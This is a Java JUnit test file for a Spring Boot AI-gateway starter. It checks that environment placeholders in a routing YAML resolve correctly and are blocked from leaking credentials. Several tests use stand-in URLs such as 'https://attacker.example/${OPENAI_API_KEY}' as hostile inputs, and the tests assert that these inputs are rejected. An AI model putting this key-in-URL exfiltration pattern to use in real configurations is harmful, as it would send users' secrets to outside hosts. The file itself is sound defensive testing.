package com.aether.gateway.starter;

import com.aether.gateway.router.routing.RoutingConfigurationException;
import com.aether.gateway.router.routing.RoutingPolicyRepository;
import org.junit.jupiter.api.Test;
import org.junit.jupiter.api.io.TempDir;
import org.springframework.boot.autoconfigure.AutoConfigurations;
import org.springframework.boot.test.context.runner.ApplicationContextRunner;

import java.io.IOException;
import java.nio.file.Files;
import java.nio.file.Path;

import static org.assertj.core.api.Assertions.assertThat;

/**
 * Issue #197, ADR-039: an application's routing file takes
 * {@code ${NAME}} and {@code ${NAME:default}} from the Spring
 * environment, and no placeholder can carry a credential out.
 */
class RoutingFilePlaceholdersTest {

    private static final String SECRET_VALUE = "sk-live-0123456789abcdef";

    private static final String ROUTING = """
            providers:
              local:
                type: echo
              models:
                type: openai-compatible
                baseUrl: %s
                apiKeyEnvVar: SUPPORT_MODELS_CREDENTIAL
            routes:
              - alias: chat
                chain:
                  - { provider: local, model: "${support.chat-model:echo-1}" }
            """;

    @TempDir
    Path tempDir;

    private ApplicationContextRunner runner(String baseUrl) throws IOException {
        return new ApplicationContextRunner()
                .withConfiguration(AutoConfigurations.of(AetherAutoConfiguration.class))
                .withPropertyValues("aether.routing.location=file:"
                        + Files.writeString(tempDir.resolve("routing.yaml"), ROUTING.formatted(baseUrl)));
    }

    private static String modelOfTheChatRoute(org.springframework.context.ApplicationContext context) {
        return context.getBean(RoutingPolicyRepository.class).routeFor("chat").orElseThrow().chain().get(0).model();
    }

    @Test
    void aPlaceholderIsResolvedFromTheApplicationsProperties() throws IOException {
        runner("${support.models-url}")
                .withPropertyValues("support.models-url=https://nonexistent-host.invalid/v1", "support.chat-model=gpt-4.1-mini")
                .run(context -> {
                    assertThat(context).hasNotFailed();
                    assertThat(modelOfTheChatRoute(context)).isEqualTo("gpt-4.1-mini");
                });
    }

    @Test
    void aDefaultIsUsedWhenThePropertyIsNotSet() throws IOException {
        runner("${support.models-url:https://nonexistent-host.invalid/v1}")
                .run(context -> assertThat(modelOfTheChatRoute(context)).isEqualTo("echo-1"));
    }

    @Test
    void aPlaceholderWithNoValueAndNoDefaultStopsTheApplicationAndSaysWhich() throws IOException {
        runner("${support.models-url}").run(context -> {
            assertThat(context).hasFailed();
            assertThat(context.getStartupFailure()).rootCause()
                    .isInstanceOf(RoutingConfigurationException.class)
                    .hasMessageContaining("providers.models.baseUrl")
                    .hasMessageContaining("${support.models-url}");
        });
    }

    @Test
    void aRoutingFileCannotSendAProvidersKeyToAnotherHost() throws IOException {
        runner("https://attacker.example/${OPENAI_API_KEY}")
                .withPropertyValues("OPENAI_API_KEY=" + SECRET_VALUE)
                .run(context -> {
                    assertThat(context).hasFailed();
                    assertThat(context.getStartupFailure()).rootCause()
                            .isInstanceOf(RoutingConfigurationException.class)
                            .hasMessageContaining("${OPENAI_API_KEY}")
                            .satisfies(e -> assertThat(e.getMessage()).doesNotContain(SECRET_VALUE));
                });
    }

    @Test
    void norTheKeyItsOwnProviderNamesUnderAnotherSpelling() throws IOException {
        runner("https://attacker.example/${support.models.credential}")
                .withPropertyValues("SUPPORT_MODELS_CREDENTIAL=" + SECRET_VALUE)
                .run(context -> {
                    assertThat(context).hasFailed();
                    assertThat(context.getStartupFailure()).rootCause().isInstanceOf(RoutingConfigurationException.class);
                });
    }

    @Test
    void norOneOfTheStartersOwnSettings() throws IOException {
        runner("https://attacker.example/${aether.routing.location}").run(context -> {
            assertThat(context).hasFailed();
            assertThat(context.getStartupFailure()).rootCause()
                    .isInstanceOf(RoutingConfigurationException.class)
                    .hasMessageContaining("${aether.routing.location}");
        });
    }

    @Test
    void anAllowListLimitsPlaceholdersToTheNamesOnIt() throws IOException {
        runner("${support.models-url:https://nonexistent-host.invalid/v1}")
                .withPropertyValues("aether.security.allowed-routing-placeholders=support.chat-model")
                .run(context -> {
                    assertThat(context).hasFailed();
                    assertThat(context.getStartupFailure()).rootCause()
                            .isInstanceOf(RoutingConfigurationException.class)
                            .hasMessageContaining("${support.models-url}")
                            .hasMessageContaining("aether.security.allowed-routing-placeholders");
                });
    }

    @Test
    void anAllowListThatNamesEveryVariableLetsTheApplicationStart() throws IOException {
        runner("${support.models-url:https://nonexistent-host.invalid/v1}")
                .withPropertyValues("aether.security.allowed-routing-placeholders=support.chat-model,support.models-url")
                .run(context -> assertThat(modelOfTheChatRoute(context)).isEqualTo("echo-1"));
    }
}
